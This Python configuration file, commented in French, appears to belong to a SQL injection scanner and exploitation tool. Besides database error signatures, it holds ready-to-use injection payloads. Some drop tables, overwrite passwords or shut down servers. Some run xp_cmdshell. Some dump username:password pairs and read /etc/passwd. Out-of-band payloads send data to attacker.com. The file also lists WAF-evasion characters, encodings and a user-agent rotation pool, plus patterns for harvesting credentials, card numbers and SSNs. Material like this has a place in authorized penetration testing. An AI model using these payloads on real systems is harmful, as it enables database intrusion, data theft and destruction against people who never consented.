#!/usr/bin/env python3
"""
📦 config.py - Configuration centrale, patterns d'erreur, signatures backend
"""

# =============================================================================
# PATTERNS D'ERREURS SQL (Détection Error-Based)
# =============================================================================
SQL_ERROR_PATTERNS = [
    # MySQL/MariaDB
    'sql syntax', 'mysql error', 'mysql_fetch', 'mysqli', 'mariadb',
    'you have an error in your sql syntax', 'sqlstate[42', 'sqlstate[42000]',
    'pdoexception', 'uncaught pdoexception', 'supplied argument is not a valid',
    'mysql_num_rows', 'mysql_result', 'mysql_connect', 'mysql_query',
    'check the manual that corresponds to your mysql server version',
    'unknown column', 'column count doesn\'t match', 'operand should contain',
    'division by zero', 'illegal mix of collations', 'subquery returns more than 1 row',

    # PostgreSQL
    'pg_query', 'pg_', 'postgresql', 'syntax error at or near',
    'pg_connect', 'pg_exec', 'pg_execute', 'unterminated quoted string',
    'invalid input syntax', 'column reference', 'operator does not exist',
    'duplicate key value', 'relation does not exist', 'permission denied',

    # MSSQL/SQL Server
    'microsoft sql server', 'mssql', 'odbc sql server', 'unclosed quotation',
    'sql server', 'sys.messages', 'line 1:', 'incorrect syntax',
    'sqlserver jdbc driver', 'com.microsoft.sqlserver', 'conversion failed',
    'invalid object name', 'must declare the scalar variable', 'truncated',
    'arithmetic overflow', 'string or binary data would be truncated',

    # Oracle
    'ora-', 'oracle', 'oci', 'oracle database', 'pl/sql',
    'oci_', 'oci8', 'ora-00', 'ora-01', 'ora-06', 'ora-12',
    'missing expression', 'invalid identifier', 'table or view does not exist',
    'from keyword not found where expected', 'insufficient privileges',

    # SQLite
    'sqlite', 'sqlite3', 'sqlite_', 'near "', 'database disk image',
    'no such table', 'no such column', 'unrecognized token',
    'ambiguous column name', 'sqlite_error', 'sqlite_busy',

    # IBM DB2
    'db2_', 'db2 sql error', 'sqlstate=', 'db2 driver', 'cli driver',
    'db2 odbc', 'ibm db2', 'sql0', 'sql1',

    # Informix
    'informix', 'ifx_', 'sqlcode=', 'isam error',

    # Sybase
    'sybase', 'sybsql', 'ctlib', 'ct_', 'syb_',

    # Access
    'microsoft access', 'microsoft jet', 'msaccess', 'odbc microsoft access',
    'jet database engine', '[microsoft][odbc',

    # Generic
    'odbc_', 'driver', 'warning:', 'fatal error', 'syntax error near',
    'quoted string not properly terminated', 'unclosed quotation mark',
    'unexpected end of sql command', 'error in your sql syntax',
    'invalid query', 'query failed', 'database error', 'sql error',
    'prepare() failed', 'execute() failed', 'statement preparation failed',
]

# =============================================================================
# SIGNATURES BACKEND (Identification SGBD)
# =============================================================================
BACKEND_SIGS = {
    'mysql': [
        'mysql', 'mysqli', 'mariadb', 'you have an error in your sql syntax',
        'sqlstate[42', 'pdoexception', 'mysql_fetch', 'pdo_mysql',
        'mysql_num_rows', 'mysql_result', 'check the manual that corresponds',
        'unknown column', 'mysql_query', 'mysql_connect'
    ],
    'postgresql': [
        'postgresql', 'pg_query', 'pg_', 'syntax error at or near',
        'pdo_pgsql', 'postgres', 'pg_connect', 'pg_exec', 'pg_execute',
        'unterminated quoted string', 'invalid input syntax', 'operator does not exist'
    ],
    'mssql': [
        'microsoft sql server', 'mssql', 'odbc sql server', 'unclosed quotation',
        'sql server', 'sys.messages', 'pdo_sqlsrv', 'line 1:',
        'sqlserver jdbc driver', 'com.microsoft.sqlserver', 'conversion failed',
        'invalid object name', 'must declare the scalar variable'
    ],
    'oracle': [
        'ora-', 'oracle', 'oci', 'oracle database', 'pl/sql', 'pdo_oci',
        'oci_', 'oci8', 'ora-00', 'ora-01', 'missing expression',
        'invalid identifier', 'from keyword not found', 'insufficient privileges'
    ],
    'sqlite': [
        'sqlite', 'sqlite3', 'sqlite_', 'near "', 'database disk image',
        'pdo_sqlite', 'no such table', 'no such column', 'unrecognized token',
        'sqlite_error', 'ambiguous column name'
    ],
    'db2': [
        'db2_', 'db2 sql error', 'sqlstate=', 'db2 driver', 'cli driver',
        'db2 odbc', 'ibm db2', 'sql0', 'sql1'
    ],
    'informix': [
        'informix', 'ifx_', 'sqlcode=', 'isam error'
    ],
    'sybase': [
        'sybase', 'sybsql', 'ctlib', 'ct_', 'syb_'
    ],
    'access': [
        'microsoft access', 'microsoft jet', 'msaccess', 'odbc microsoft access',
        'jet database engine', '[microsoft][odbc'
    ],
}

# =============================================================================
# PAYLOADS PAR CATÉGORIE
# =============================================================================
PAYLOADS = {
    'quick': [
        "'", '"', "1'", "1\"", "'--", "\"--",
        "' OR '1'='1", "\" OR \"1\"=\"1",
        "') OR ('1'='1", "\") OR (\"1\"=\"1",
        "' OR 1=1#", "\" OR 1=1#",
    ],
    'error_based': [
        "' OR '1'='1", "\" OR \"1\"=\"1", "' OR 1=1--", "\" OR 1=1--",
        "1' OR '1'='1", "admin'--", "' OR ''='", "\" OR \"\"=\"",
        "') OR ('x'='x", "' OR 1=1 LIMIT 1--", "1' OR 1=1#",
        "'/**/OR/**/'1'='1", "'/*!50000OR*/'1'='1",
        "' AND 'x'='x", "\" AND \"x\"=\"x",
        "' OR 'a'='a", "\" OR \"a\"=\"a",
        "1' OR '1'='1' --", "1\" OR \"1\"=\"1\" --",
        "') OR '1'='1'--", "\") OR \"1\"=\"1\"--",
        "' OR '1'='1'/*", "\" OR \"1\"=\"1\"/*",
    ],
    'union_based': [
        "' UNION SELECT NULL--", "\" UNION SELECT NULL--",
        "' UNION SELECT NULL,NULL--", "' UNION SELECT 1,2,3--",
        "' UNION SELECT NULL,NULL,NULL--", "' UNION SELECT 1,2,3,4--",
        "' UNION SELECT @@version,NULL--",
        "' UNION SELECT database(),NULL--",
        "' UNION SELECT table_name FROM information_schema.tables--",
        "' UNION SELECT column_name FROM information_schema.columns--",
        "' UNION ALL SELECT NULL--",
        "' UNION ALL SELECT 1,2,3--",
        "' ORDER BY 1--", "' ORDER BY 2--", "' ORDER BY 3--",
        "' GROUP BY 1--", "' GROUP BY 2--",
        "' UNION SELECT NULL,NULL,NULL,NULL,NULL--",
    ],
    'boolean_based': [
        "' AND 1=1--", "' AND 1=2--",
        "\" AND 1=1--", "\" AND 1=2--",
        "' AND '1'='1", "' AND '1'='2",
        "1 AND 1=1", "1 AND 1=2",
        "' AND 'a'='a", "' AND 'a'='b",
        "\" AND \"a\"=\"a", "\" AND \"a\"=\"b",
        "') AND ('1'='1", "') AND ('1'='2",
        "' AND '1'='1'--", "' AND '1'='2'--",
        "1' AND '1'='1", "1' AND '1'='2",
        "' AND SUBSTRING(@@version,1,1)='5",
    ],
    'time_based': [
        "' AND SLEEP(2)--", "\" AND SLEEP(2)--",
        "1; WAITFOR DELAY '0:0:2'--",
        "' OR IF(1=1,SLEEP(3),0)--",
        "1' AND SLEEP(3)--", "' AND SLEEP(3)--",
        "' OR IF(1=1,BENCHMARK(5000000,MD5(1)),0)--",
        "'; SELECT PG_SLEEP(2)--", "1' AND (SELECT SLEEP(3))--",
        "' AND (SELECT * FROM (SELECT(SLEEP(3)))a)--",
        "' WAITFOR DELAY '0:0:3'--",
        "'; WAITFOR DELAY '0:0:3'--",
        "1' AND BENCHMARK(5000000,MD5(1))--",
        "' OR SLEEP(3)--", "\" OR SLEEP(3)--",
        "'; IF(1=1) WAITFOR DELAY '0:0:3'--",
    ],
    'stacked_queries': [
        "'; DROP TABLE users--",
        "'; INSERT INTO users VALUES('hacker','pass')--",
        "'; UPDATE users SET password='hacked' WHERE id=1--",
        "'; SELECT SLEEP(3)--",
        "1; SELECT * FROM users--",
        "'; EXEC xp_cmdshell('dir')--",
        "'; SHUTDOWN--",
    ],
    'out_of_band': [
        "'; EXEC master..xp_dirtree '\\\\attacker.com\\share'--",
        "'; SELECT LOAD_FILE(CONCAT('\\\\\\\\',@@version,'.attacker.com\\\\'))--",
        "' UNION SELECT LOAD_FILE('\\\\\\\\attacker.com\\\\share')--",
    ],
    'exploitation': {
        'mysql': [
            "' UNION SELECT @@version,NULL--",
            "' UNION SELECT database(),NULL--",
            "' UNION SELECT user(),NULL--",
            "' UNION SELECT @@hostname,NULL--",
            "' UNION SELECT @@datadir,NULL--",
            "' UNION SELECT schema_name FROM information_schema.schemata--",
            "' UNION SELECT table_name FROM information_schema.tables WHERE table_schema=database()--",
            "' UNION SELECT column_name FROM information_schema.columns WHERE table_name='users'--",
            "' UNION SELECT CONCAT(username,':',password) FROM users--",
            "' UNION SELECT LOAD_FILE('/etc/passwd')--",
        ],
        'postgresql': [
            "' UNION SELECT version(),NULL--",
            "' UNION SELECT current_database(),NULL--",
            "' UNION SELECT current_user,NULL--",
            "' UNION SELECT inet_server_addr(),NULL--",
            "' UNION SELECT datname FROM pg_database--",
            "' UNION SELECT tablename FROM pg_tables--",
            "' UNION SELECT column_name FROM information_schema.columns--",
        ],
        'mssql': [
            "' UNION SELECT @@version,NULL--",
            "' UNION SELECT db_name(),NULL--",
            "' UNION SELECT system_user,NULL--",
            "' UNION SELECT host_name(),NULL--",
            "' UNION SELECT name FROM sys.databases--",
            "' UNION SELECT name FROM sys.tables--",
            "' UNION SELECT name FROM sys.columns--",
            "'; EXEC xp_cmdshell 'whoami'--",
        ],
        'oracle': [
            "' UNION SELECT banner,NULL FROM v$version--",
            "' UNION SELECT sys.database_name,NULL FROM dual--",
            "' UNION SELECT user,NULL FROM dual--",
            "' UNION SELECT table_name,NULL FROM all_tables--",
            "' UNION SELECT column_name,NULL FROM all_tab_columns--",
        ],
        'sqlite': [
            "' UNION SELECT sqlite_version(),NULL--",
            "' UNION SELECT 'sqlite',NULL--",
            "' UNION SELECT sql,NULL FROM sqlite_master--",
            "' UNION SELECT name,NULL FROM sqlite_master WHERE type='table'--",
        ],
    },
}

# =============================================================================
# CONFIGURATION GLOBALE
# =============================================================================
class ScannerConfig:
    # Timeouts
    REQUEST_TIMEOUT = 5
    TIME_BASED_TIMEOUT = 8
    BLIND_TIMEOUT = 15

    # Seuils de détection
    SIMILARITY_THRESHOLD_HIGH = 0.90      # TRUE doit ressembler à baseline
    SIMILARITY_THRESHOLD_LOW = 0.80       # FALSE doit être différent
    TIME_DELAY_THRESHOLD = 2.5            # Seuil minimum pour time-based
    TIME_DELAY_TOLERANCE = 0.5            # Tolérance pour les délais

    # Scoring
    CONFIDENCE_HIGH = 'HIGH'
    CONFIDENCE_MEDIUM = 'MEDIUM'
    CONFIDENCE_LOW = 'LOW'

    # WAF Detection
    WAF_PATTERNS = [
        'access denied', 'blocked', 'forbidden', 'waf', 'firewall',
        'security check', 'captcha', '403 forbidden', '406 not acceptable',
        'request was blocked', 'incident id', 'reference id', 'cloudflare',
        'incapsula', 'imperva', 'akamai', 'mod_security', 'modsecurity',
        'wordfence', 'sucuri', 'barracuda', 'f5 bigip', 'citrix netscaler'
    ]

    # Redirections
    REDIRECT_PATTERNS = ['login', 'signin', 'auth', 'session', 'timeout', 'error', 'denied']

    # Normalisation HTML (éléments à ignorer)
    HTML_IGNORE_PATTERNS = [
        r'name="[^"]*token[^"]*" value="[^"]*"',  # CSRF tokens
        r'name="[^"]*nonce[^"]*" value="[^"]*"',  # Nonces
        r'\d{4}-\d{2}-\d{2}T\d{2}:\d{2}:\d{2}',   # ISO dates
        r'\d{10,}',                                # Unix timestamps
        r'session_id=[a-f0-9]+',                   # Session IDs
        r'csrf=[a-f0-9]+',                         # CSRF params
        r'_token=[a-zA-Z0-9]+',                    # Laravel tokens
        r'authenticity_token=[a-zA-Z0-9+/=]+',     # Rails tokens
    ]

    # User-Agent par défaut
    USER_AGENT = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36'

    # Parallel execution
    MAX_WORKERS = 5
    BATCH_SIZE = 10

    # Retry logic
    MAX_RETRIES = 3
    RETRY_DELAY = 1

    # Rate limiting
    REQUESTS_PER_SECOND = 5
    DELAY_BETWEEN_REQUESTS = 0.2

    # Headers par défaut
    DEFAULT_HEADERS = {
        'User-Agent': USER_AGENT,
        'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8',
        'Accept-Language': 'en-US,en;q=0.5',
        'Accept-Encoding': 'gzip, deflate',
        'Connection': 'keep-alive',
        'Upgrade-Insecure-Requests': '1'
    }

# =============================================================================
# USER-AGENTS POOL (Pour rotation et évasion WAF)
# =============================================================================
USER_AGENTS_POOL = [
    # Android Mobile
    'Mozilla/5.0 (Linux; Android 7.1.1; E6553 Build/32.4.A.1.54) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/66.0.3359.158 Mobile Safari/537.36',
    'Mozilla/5.0 (Linux; Android 6.0.1; SM-J510FN Build/MMB29M; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/52.0.2743.98 Mobile Safari/537.36 YandexSearch/6.45',
    'Mozilla/5.0 (Linux; Android 6.0.1; D6503 Build/23.5.A.0.575) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/51.0.2704.81 Mobile Safari/537.36',
    'Mozilla/5.0 (Linux; Android 7.0; SM-G920F Build/NRD90M; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/61.0.3163.98 Mobile Safari/537.36',
    'Mozilla/5.0 (Linux; Android 8.1.0; Nexus 5X Build/OPM3.171019.016) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/66.0.3359.158 Mobile Safari/537.36',
    'Mozilla/5.0 (Linux; Android 7.0; Redmi Note 4 Build/NRD90M; wv) AppleWebKit/537.36 (KHTML, like Gecko) Version/4.0 Chrome/66.0.3359.158 Mobile Safari/537.36',

    # Windows Chrome
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/66.0.3359.181 Safari/537.36',
    'Mozilla/5.0 (Windows NT 6.1; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/66.0.3359.181 Safari/537.36',
    'Mozilla/5.0 (Windows NT 10.0; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/65.0.3325.181 Safari/537.36',
    'Mozilla/5.0 (Windows NT 6.3; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/66.0.3359.139 Safari/537.36',
    'Mozilla/5.0 (Windows NT 10.0) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/66.0.3359.139 Safari/537.36',

    # Windows Firefox
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:60.0) Gecko/20100101 Firefox/60.0',
    'Mozilla/5.0 (Windows NT 6.1; Win64; x64; rv:57.0) Gecko/20100101 Firefox/57.0',
    'Mozilla/5.0 (Windows NT 10.0; WOW64; rv:55.0) Gecko/20100101 Firefox/55.0',

    # Windows Edge
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/52.0.2743.116 Safari/537.36 Edge/15.15063',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/58.0.3029.110 Safari/537.36 Edge/16.16299',

    # Windows IE
    'Mozilla/5.0 (Windows NT 10.0; WOW64; Trident/7.0; rv:11.0) like Gecko',
    'Mozilla/5.0 (Windows NT 6.1; WOW64; Trident/7.0; rv:11.0) like Gecko',
    'Mozilla/4.0 (compatible; MSIE 8.0; Windows NT 6.1; Trident/4.0)',
    'Mozilla/4.0 (compatible; MSIE 7.0; Windows NT 6.1; WOW64; Trident/7.0)',

    # Mac Safari
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_13_4) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/11.1 Safari/605.1.15',
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_13_2) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/66.0.3359.170 Safari/537.36',
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_12_6) AppleWebKit/603.3.8 (KHTML, like Gecko) Version/10.1.2 Safari/603.3.8',

    # Mac Chrome
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_13_1) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/66.0.3359.170 Safari/537.36',
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_12_4) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/65.0.3325.162 Safari/537.36',

    # iPhone
    'Mozilla/5.0 (iPhone; CPU iPhone OS 11_3_1 like Mac OS X) AppleWebKit/604.1.34 (KHTML, like Gecko) Version/11.0 Mobile/15E302 Safari/604.1',
    'Mozilla/5.0 (iPhone; CPU iPhone OS 11_2 like Mac OS X) AppleWebKit/604.1.34 (KHTML, like Gecko) CriOS/66.0.3359.122 Mobile/15C114 Safari/604.1',
    'Mozilla/5.0 (iPhone; CPU iPhone OS 10_3_3 like Mac OS X) AppleWebKit/603.3.8 (KHTML, like Gecko) Version/10.0 Mobile/14G60 Safari/602.1',

    # iPad
    'Mozilla/5.0 (iPad; CPU OS 11_3_1 like Mac OS X) AppleWebKit/604.1.34 (KHTML, like Gecko) Version/11.0 Mobile/15E302 Safari/604.1',
    'Mozilla/5.0 (iPad; CPU OS 10_3_3 like Mac OS X) AppleWebKit/603.3.8 (KHTML, like Gecko) Version/10.0 Mobile/14G60 Safari/602.1',

    # Linux
    'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/66.0.3359.181 Safari/537.36',
    'Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:60.0) Gecko/20100101 Firefox/60.0',
    'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Ubuntu Chromium/66.0.3359.139 Chrome/66.0.3359.139 Safari/537.36',

    # Opera
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/66.0.3359.170 Safari/537.36 OPR/53.0.2907.99',
    'Mozilla/5.0 (Windows NT 6.1; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/65.0.3325.181 Safari/537.36 OPR/52.0.2871.99',

    # Yandex Browser
    'Mozilla/5.0 (Windows NT 10.0; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/65.0.3325.181 YaBrowser/18.4.0.2080 Yowser/2.5 Safari/537.36',
    'Mozilla/5.0 (Windows NT 6.1; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/62.0.3202.94 YaBrowser/17.11.1.988 Safari/537.36',

    # QQ Browser
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/53.0.2785.116 Safari/537.36 QQBrowser/9.4.9268.400',
    'Mozilla/5.0 (Windows NT 6.1) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/50.0.2661.273 Safari/537.36 QQBrowser/9.5.9092.400',

    # UC Browser
    'Mozilla/5.0 (Windows NT 6.1; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/50.0.2661.102 UBrowser/5.7.14377.38 Safari/537.36',
    'Mozilla/5.0 (Windows NT 10.0; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/50.0.2661.102 UBrowser/5.7.15319.5 Safari/537.36',

    # Vivaldi
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/65.0.3325.183 Safari/537.36 Vivaldi/1.96.1147.42',
    'Mozilla/5.0 (Windows NT 6.1; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/65.0.3325.183 Safari/537.36 Vivaldi/1.96.1147.42',

    # Maxthon
    'Mozilla/5.0 (Windows NT 6.1) AppleWebKit/537.36 (KHTML, like Gecko) Maxthon/4.9.4.1000 Chrome/39.0.2146.0 Safari/537.36',
    'Mozilla/5.0 (Windows NT 10.0; WOW64) AppleWebKit/537.36 (KHTML, like Gecko) Maxthon/5.2.7.2000 Chrome/55.0.2883.87 Safari/537.36',
]

# =============================================================================
# TECHNIQUES D'ENCODAGE ET D'ÉVASION
# =============================================================================
ENCODING_TECHNIQUES = {
    'url': lambda x: x.replace('%', '%25').replace('\'', '%27').replace('"', '%22').replace(' ', '%20'),
    'double_url': lambda x: x.replace('%', '%2525').replace('\'', '%2527').replace('"', '%2522'),
    'hex': lambda x: '0x' + x.encode('utf-8').hex(),
    'unicode': lambda x: ''.join(f'\\u{ord(c):04x}' for c in x),
    'html': lambda x: ''.join(f'&#{ord(c)};' for c in x),
}

# Caractères de contournement WAF
WAF_BYPASS_CHARS = [
    '/**/', '/*comment*/', '/*!50000*/', '/*!12345*/',
    '%09', '%0A', '%0B', '%0C', '%0D', '%20', '%2B',
    '()', '``', '[]', '{}',
]

# Préfixes/Suffixes pour l'évasion
EVASION_WRAPPERS = {
    'comment': ['/*{}*/', '/*!{}*/', '/*! {} */'],
    'encoding': ['CHAR({})', 'CONCAT({})', 'UNHEX({})'],
    'case': ['{}', '{}.upper()', '{}.lower()'],
}

# =============================================================================
# PATTERNS DE SUCCÈS D'EXPLOITATION
# =============================================================================
EXPLOITATION_SUCCESS_PATTERNS = {
    'version': [
        r'\d+\.\d+\.\d+',
        r'mysql.*\d+\.\d+',
        r'postgresql.*\d+\.\d+',
        r'microsoft sql server.*\d+',
        r'oracle.*\d+',
        r'sqlite.*\d+\.\d+',
    ],
    'database': [
        r'[a-zA-Z_][a-zA-Z0-9_]*',  # Nom de base de données valide
    ],
    'user': [
        r'[a-zA-Z_][a-zA-Z0-9_]*@[a-zA-Z0-9.-]+',  # user@host
        r'[a-zA-Z_][a-zA-Z0-9_]*',  # username simple
    ],
    'table': [
        r'[a-zA-Z_][a-zA-Z0-9_]*',  # Nom de table
    ],
    'column': [
        r'[a-zA-Z_][a-zA-Z0-9_]*',  # Nom de colonne
    ],
}

# =============================================================================
# PAYLOADS DE TEST RAPIDE (TRIAGE)
# =============================================================================
QUICK_TEST_PAYLOADS = [
    "'", '"', '`',
    "1'", "1\"", "1`",
    "' OR '1'='1", "\" OR \"1\"=\"1",
    "' AND '1'='2", "\" AND \"1\"=\"2",
    "' OR 1=1--", "\" OR 1=1--",
    "'; WAITFOR DELAY '0:0:3'--",
    "' AND SLEEP(3)--",
]

# =============================================================================
# CONFIGURATION DES MODULES DE DÉTECTION
# =============================================================================
DETECTION_CONFIG = {
    'error_based': {
        'enabled': True,
        'confidence': 'HIGH',
        'max_payloads': 20,
    },
    'boolean_based': {
        'enabled': True,
        'confidence': 'MEDIUM',
        'max_payloads': 15,
        'require_both_responses': True,  # TRUE et FALSE doivent être différents
    },
    'time_based': {
        'enabled': True,
        'confidence': 'HIGH',
        'max_payloads': 10,
        'delay_seconds': 3,
        'min_delay_threshold': 2.5,
    },
    'union_based': {
        'enabled': True,
        'confidence': 'HIGH',
        'max_payloads': 25,
        'max_columns': 10,  # Tester jusqu'à 10 colonnes
    },
}

# =============================================================================
# PATTERNS DE CONTENU SENSIBLE
# =============================================================================
SENSITIVE_DATA_PATTERNS = {
    'credentials': [
        r'(?i)(password|passwd|pwd|pass)\s*[:=]\s*[^\s]+',
        r'(?i)(username|user|login)\s*[:=]\s*[^\s]+',
        r'(?i)(api[_-]?key|apikey|api[_-]?token)\s*[:=]\s*[^\s]+',
    ],
    'emails': [
        r'[a-zA-Z0-9._%+-]+@[a-zA-Z0-9.-]+\.[a-zA-Z]{2,}',
    ],
    'phone': [
        r'\+?[1-9]\d{1,14}',
        r'\(\d{3}\)\s*\d{3}-\d{4}',
    ],
    'credit_card': [
        r'\b\d{4}[- ]?\d{4}[- ]?\d{4}[- ]?\d{4}\b',
    ],
    'ssn': [
        r'\b\d{3}-\d{2}-\d{4}\b',
    ],
}

# =============================================================================
# CWE & OWASP MAPPING
# =============================================================================
VULNERABILITY_MAPPING = {
    'sqli': {
        'cwe': 'CWE-89',
        'owasp': 'A03:2021 - Injection',
        'cvss_base': 9.8,
        'severity': 'CRITICAL',
    },
    'sqli_blind': {
        'cwe': 'CWE-89',
        'owasp': 'A03:2021 - Injection',
        'cvss_base': 8.6,
        'severity': 'HIGH',
    },
    'sqli_time_based': {
        'cwe': 'CWE-89',
        'owasp': 'A03:2021 - Injection',
        'cvss_base': 8.2,
        'severity': 'HIGH',
    },
}

# =============================================================================
# MESSAGES D'ERREUR PERSONNALISÉS
# =============================================================================
ERROR_MESSAGES = {
    'connection_error': 'Impossible de se connecter à la cible',
    'timeout': 'Délai d\'attente dépassé',
    'waf_detected': 'WAF/IPS détecté - Considérez l\'utilisation de techniques d\'évasion',
    'rate_limit': 'Limitation de débit détectée',
    'authentication_required': 'Authentification requise',
    'no_vulnerability': 'Aucune vulnérabilité SQL injection détectée',
}

# =============================================================================
# HELPER FUNCTIONS
# =============================================================================
def get_random_user_agent():
    """
    Retourne un User-Agent aléatoire du pool
    """
    import random
    return random.choice(USER_AGENTS_POOL)

def get_user_agent_by_platform(platform='windows'):
    """
    Retourne un User-Agent aléatoire pour une plateforme spécifique

    Args:
        platform: 'windows', 'mac', 'linux', 'android', 'ios'
    """
    import random

    platform_agents = {
        'windows': [ua for ua in USER_AGENTS_POOL if 'Windows' in ua],
        'mac': [ua for ua in USER_AGENTS_POOL if 'Macintosh' in ua],
        'linux': [ua for ua in USER_AGENTS_POOL if 'Linux' in ua and 'Android' not in ua],
        'android': [ua for ua in USER_AGENTS_POOL if 'Android' in ua],
        'ios': [ua for ua in USER_AGENTS_POOL if 'iPhone' in ua or 'iPad' in ua],
    }

    agents = platform_agents.get(platform.lower(), USER_AGENTS_POOL)
    return random.choice(agents) if agents else USER_AGENTS_POOL[0]

